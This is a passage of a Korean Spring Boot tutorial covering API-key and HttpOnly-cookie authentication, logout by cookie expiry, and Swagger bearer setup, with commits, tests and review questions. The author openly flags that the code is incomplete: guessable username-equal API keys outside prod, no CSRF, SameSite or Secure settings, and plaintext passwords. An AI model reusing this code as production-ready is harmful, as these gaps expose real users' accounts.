    Note over S: Authorize 에 user1 입력 후에는 header 가 붙어 header 로 인증
```

### 다른 선택지

| 선택 | 이 프로젝트 | 다른 방식 |
|---|---|---|
| 개발용 API key | 샘플 회원만 username 과 같게 | 고정된 UUID 를 문서에 적어 둠, 개발용 로그인 스크립트 |
| profile 확인 | static `AppConfig.isNotProd()` | 샘플 데이터 빈에 `@Profile("!prod")`, `Environment` 를 직접 주입 |
| 로그아웃 HTTP 메서드 | `DELETE /logout` | `POST /logout`. 둘 다 상태를 바꾸므로 GET 은 피함 |
| 로그아웃 범위 | 브라우저 쿠키만 지움 | 서버의 API key 를 새로 발급해 이전 key 를 무효로 만듦 |

### 자주 하는 실수

- 쿠키를 지울 때 `Path` 를 빼먹기. 기본 Path 가 요청 경로의 디렉터리(`/api/v1/members`)가 되어 `Path=/` 쿠키가 지워지지 않습니다. 064 에서 발급과 삭제가 같은 `setCookie` 를 거치게 한 이유입니다.
- 로그아웃하면 API key 도 무효가 된다고 생각하기. 서버 상태는 바뀌지 않습니다.
- 개발 DB(`db_dev` 파일)에 회원이 이미 있으면 `BaseInitData.work1()` 은 아무것도 하지 않습니다. 059 이전에 만든 DB 라면 샘플 회원의 API key 는 UUID 그대로이므로, DB 파일을 지우고 다시 실행해야 `Bearer user1` 이 됩니다.
- profile 판단을 뒤집어 쓰기. 예를 들어 `isTest()` 를 `!environment.matchesProfiles("test")` 로 쓰면 이름과 반대로 동작하는데, 아무도 부르지 않으면 테스트로도 드러나지 않습니다.

### 커밋

#### 058 🔴 샘플 회원은 username 을 apiKey 로 써도 인증되는지 테스트
**53강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/058) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/058)

```java
mvc.perform(
        get("/api/v1/members/me")
                .header("Authorization", "Bearer user1")
)
```

**테스트** `내 정보, 샘플 회원은 username 을 apiKey 로 써도 인증`(새 테스트): `data.id` 가 user1. 지금은 API key 가 UUID 라 401-3 이 나서 실패합니다. 실패 1개, 전체 31개.

#### 059 🟢 샘플 회원의 apiKey 를 username 과 같게 맞춤
**53강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/059) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/059)

```java
// Member
public void modifyApiKey(String apiKey) {
    this.apiKey = apiKey;
}

// BaseInitData.work1()
for (Member member : List.of(memberSystem, memberAdmin, memberUser1, memberUser2, memberUser3)) {
    member.modifyApiKey(member.getUsername());
}
```

- 이전에는 가입만 하고 끝났고, 이후에는 가입한 뒤 API key 를 username 으로 바꿉니다.
- `work1()` 은 `@Transactional` 이라 save 할 필요 없이 변경 감지로 UPDATE 됩니다.
- 새로 가입하는 회원은 여전히 UUID 를 받습니다.

**테스트** 31개 모두 통과.

#### 060 운영 모드에서는 샘플 회원 apiKey 를 username 으로 바꾸지 않음
**54강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/060) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/060)

```java
@Configuration
public class AppConfig {
    private static Environment environment;

    @Autowired
    public void setEnvironment(Environment environment) {
        AppConfig.environment = environment;
    }

    public static boolean isProd() {
        return environment.matchesProfiles("prod");
    }

    public static boolean isNotProd() {
        return !isProd();
    }
    // isDev(), isTest() 도 같은 모양
}

// BaseInitData.work1()
if (AppConfig.isNotProd()) {
    for (Member member : ...) member.modifyApiKey(member.getUsername());
}
```

- static 필드는 생성자가 아니라 `@Autowired` setter 로 채웁니다. 스프링이 `AppConfig` 빈을 만들 때 한 번 호출합니다.

**테스트** 31개 모두 통과(test profile 이라 바뀐 상태). prod profile 로는 실행해 보지 않았습니다.

#### 061 🔴 로그아웃하면 apiKey 쿠키가 지워지는지 테스트
**55강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/061) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/061)

```java
Cookie apiKeyCookie = result.getResponse().getCookie("apiKey");
assertThat(apiKeyCookie.getValue()).isEmpty();
assertThat(apiKeyCookie.getMaxAge()).isEqualTo(0);
assertThat(apiKeyCookie.getPath()).isEqualTo("/");
assertThat(apiKeyCookie.isHttpOnly()).isTrue();
```

**테스트** `로그아웃`(새 테스트): `DELETE /api/v1/members/logout` → 200 `200-1` `로그아웃 되었습니다.`, 위 쿠키 조건. API 가 없어서 실패합니다. 실패 1개, 전체 32개.

#### 062 🟢 로그아웃 구현: apiKey 쿠키를 Max-Age=0 으로 덮어씀
**55강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/062) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/062)

```java
// ApiV1MemberController
@DeleteMapping("/logout")
public RsData<Void> logout() {
    rq.deleteCookie("apiKey");

    return new RsData<>("200-1", "로그아웃 되었습니다.");
}

// Rq
public void deleteCookie(String name) {
    Cookie cookie = new Cookie(name, "");
    cookie.setPath("/");
    cookie.setHttpOnly(true);
    cookie.setMaxAge(0);

    resp.addCookie(cookie);
}
```

- 로그아웃은 인증이 필요 없습니다. 쿠키가 없거나 key 가 틀려도 "지우는 쿠키"를 내려주면 그만입니다.

**테스트** 32개 모두 통과.

#### 063 Swagger UI 에 Authorize 버튼 추가
**57강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/063) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/063)

```java
// SpringDocConfig
@SecurityScheme(
        name = "bearerAuth",
        type = SecuritySchemeType.HTTP,
        scheme = "bearer"
)

// 회원·글·댓글 컨트롤러
@SecurityRequirement(name = "bearerAuth")
```

- Authorize 에 `user1` 을 넣으면 Swagger UI 가 보내는 요청에 `Authorization: Bearer user1` 이 붙습니다.
- 클래스에 붙였으므로 조회 API 에도 자물쇠가 보이지만, 조회는 `rq.getActor()` 를 부르지 않으므로 여전히 인증 없이 됩니다.

**테스트** 32개 모두 통과. 임시 테스트로 `/v3/api-docs/apiV1` 에 `bearerAuth` 스킴과 글 작성 API 의 `security` 항목이 있는 것을 확인했습니다(커밋하지 않음).

#### 064 🔵 deleteCookie 가 setCookie(name, null) 을 부르도록 정리
**59강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/064) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/064)

```java
public void setCookie(String name, String value) {
    if (value == null) value = "";

    Cookie cookie = new Cookie(name, value);
    cookie.setPath("/");
    cookie.setHttpOnly(true);

    if (value.isBlank()) cookie.setMaxAge(0);

    resp.addCookie(cookie);
}

public void deleteCookie(String name) {
    setCookie(name, null);
}
```

- 이전에는 `Path=/`, `HttpOnly` 설정이 두 메서드에 따로 있었고, 이후에는 `setCookie` 한 곳에만 있습니다. 한쪽만 고쳐서 삭제가 조용히 실패하는 일을 막습니다.

**테스트** 32개 그대로 통과. `로그인` 과 `로그아웃` 테스트가 두 경로의 쿠키 속성을 함께 지킵니다.

### 복습 질문

<details>
<summary>운영 서버에서 샘플 회원의 API key 를 username 으로 두면 무엇이 위험한가?</summary>

`Authorization: Bearer admin` 처럼 짐작할 수 있는 값만으로 그 회원이 될 수 있습니다.
</details>

<details>
<summary>로그아웃 응답의 쿠키에 <code>Path=/</code> 를 빼면 어떻게 되나?</summary>

Path 가 `/api/v1/members` 인 새 쿠키로 취급되어 원래의 `Path=/` 쿠키가 남습니다. 로그아웃해도 계속 로그인 상태입니다.
</details>

<details>
<summary>로그아웃한 뒤 예전에 복사해 둔 API key 를 header 로 보내면?</summary>

인증됩니다. 로그아웃은 브라우저의 쿠키만 지우고, 서버의 API key 는 바꾸지 않습니다.
</details>

---

## 3부 정리

**057** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/057) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/057) — 2부 9단원과 3부 문서, README 를 갱신한 커밋입니다. 코드 변경은 없습니다 (테스트 30개 통과).

- localStorage 에 둔 API key 는 XSS 스크립트가 읽을 수 있습니다(10단원).
- 로그인하면 서버가 `Set-Cookie: apiKey=...; Path=/; HttpOnly` 로 API key 를 내려줍니다(052). 브라우저는 이 값을 JavaScript 에 보여 주지 않고 요청마다 자동으로 보냅니다.
- `Rq.getActor()` 는 `Authorization` header 를 먼저 보고, 없으면 `apiKey` 쿠키를 봅니다(054). 같은 API 를 앱(header)과 웹(쿠키)이 함께 씁니다.
- 쿠키를 만드는 일도, 읽는 일도 `Rq` 에 모았습니다(050, 055, 056).

**078** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/078) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/078) — 13단원과 4부 문서, README 를 갱신한 커밋입니다. 코드 변경은 없습니다 (테스트 39개 통과).

- 로그아웃하면 서버가 같은 이름·Path 의 쿠키를 `Max-Age=0` 으로 덮어써 지웁니다(062). 발급과 삭제는 같은 `setCookie` 를 거칩니다(064).
- 운영이 아닐 때는 샘플 회원의 API key 가 username 과 같아서 `Bearer user1` 로 바로 시험할 수 있습니다(059, 060). Swagger UI 의 Authorize 로 header 인증도 시험할 수 있습니다(063).

**남은 문제**

| 문제 | 설명 |
|---|---|
| 쿠키 인증은 CSRF 에 노출된다 | 다른 사이트가 만든 요청에도 쿠키가 붙을 수 있음. `SameSite` 를 지정하지 않아 브라우저 기본값에 맡기고 있음 |
| `Secure` 속성이 없다 | HTTPS 가 아닌 연결에도 쿠키가 실림 |
| 쿠키에 만료가 없다 | 세션 쿠키라 브라우저를 닫으면 사라져 다시 로그인해야 함 |
| 로그아웃해도 API key 는 서버에서 유효하다 | 쿠키만 지울 뿐, 복사해 둔 key 는 계속 쓸 수 있음 |
| 로그인 응답 body 에도 `apiKey` 가 있다 | 웹 프론트엔드가 이를 저장하면 HttpOnly 를 쓴 의미가 사라짐 |
| 인증할 때마다 DB 를 조회한다 | `findByApiKey` 가 요청마다 실행됨. 4부에서 다룸 |
| 2부에서 넘어온 문제 | `rq.getActor()` 호출 누락, 평문 비밀번호, 만료 없는 API key, 동시 가입 시 500 |
